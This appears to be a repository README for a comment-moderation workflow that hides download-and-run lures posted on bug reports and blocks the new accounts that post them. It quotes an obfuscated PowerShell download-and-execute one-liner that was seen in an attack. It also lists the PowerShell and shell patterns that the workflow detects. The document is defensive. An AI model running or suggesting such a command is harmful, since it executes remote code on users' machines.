# Comment moderation

The `Comment moderation` workflow (`.github/workflows/comment-moderation.yml`) stops comments that
tell readers to run a command or to download a file. Such comments attack the users who send bug
reports: on 2026-12-08, seven accounts made on the same day posted
`iex (irm ("w{0}nsys.{1}bs" -f "i","s"))` as a "fix" on bug reports from the app (issue #26648).

## What it does

The workflow runs on each new or edited comment on an issue, a pull request or a discussion. The
job starts only when the author is not a bot and GitHub marks the author as `NONE`,
`FIRST_TIME_CONTRIBUTOR` or `FIRST_TIMER`. Other comments make a skipped run that uses no runner.

`scripts/comment-moderation.ts` then:

1. Looks for lures in the comment text: PowerShell download and run (`iex`, `irm`, `iwr`,
   `Invoke-Expression`), encoded PowerShell, a download piped to a shell, `mshta` and other system
   programs that run downloads, "Win+R" or "paste this into PowerShell", links to programs, and
   links to archives on unknown hosts or with a password.
2. Ignores install commands from the hosts in `TRUSTED_HOSTS` and release downloads of
   `nightly-labs` on GitHub, so that `curl -fsSL https://claude.ai/install.sh | bash` is not a lure.
3. Does nothing when the account is 60 days old or older, or when the author has access to the
   repository.
4. Hides every other comment, also a comment with no lure. A comment with no lure is hidden as
   off-topic. Its author is not blocked, and no warning is posted.
5. Hides a comment with a lure as spam, blocks the author in the organization, and posts one
   warning on the issue or discussion. An edit of a hidden comment hides it again, without a second
   block or warning.

On the 30 days before 2026-12-08, the rules found 8 of 904 outside comments. All 8 were this attack.

The script never runs the comment text. The job checks out only the script from the default branch.

## Setup

The repository token can hide comments and post the warning. It cannot block users in the
organization. For the block, the workflow needs a GitHub App that is installed on `nightly-labs`
with the organization permission **Blocking users: Read and write** and no other permission:

- Repository variable `MODERATION_APP_CLIENT_ID`: the client ID of the app.
- Repository secret `MODERATION_APP_PRIVATE_KEY`: a private key of the app.

Do not add the permission to the public `OpenBotGit` app: each user who installs it would have to
accept it.

Without the variable, the workflow still hides the comment and warns, and the run shows a warning
that the author was not blocked.

## Wrong block

1. Unblock the user: `gh api -X DELETE orgs/nightly-labs/blocks/<login>`, or Organization settings >
   Moderation > Blocked users.
2. Show the comment again: on the comment, select **Unhide**.
3. Delete the warning comment.
4. Add the host of the command to `TRUSTED_HOSTS`, or change the rule, and add the case to
   `scripts/comment-moderation-e2e.ts`.

A useful comment from a new account is hidden as off-topic. To show it, select **Unhide** on the
comment. The next edit of the comment hides it again until the account is 60 days old.

To test a rule change on real comments, save comments as JSON lines with `login`, `html_url` and
`body`, then run `bun scripts/comment-moderation.ts scan <file.jsonl>`. It makes no GitHub call.
